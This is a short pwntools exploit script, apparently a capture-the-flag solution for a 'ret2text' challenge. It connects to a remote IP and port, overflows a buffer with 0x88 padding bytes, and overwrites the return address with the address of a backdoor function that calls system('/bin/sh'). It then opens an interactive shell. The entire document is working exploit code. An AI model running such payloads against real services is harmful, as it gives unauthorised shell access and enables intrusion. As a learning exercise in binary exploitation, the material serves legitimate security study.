from pwn import *
context(os='linux',arch='amd64',log_level='debug')
#p=process('./ret2text')
p=remote('124.223.158.81',28282)
#text:000000000040063B lea rdi, command ; "/bin/sh"，后门函数始
system_bin_sh=0x40063b
payload=b'a'*0x88+p64(system_bin_sh)
p.sendline(payload)
p.interactive()

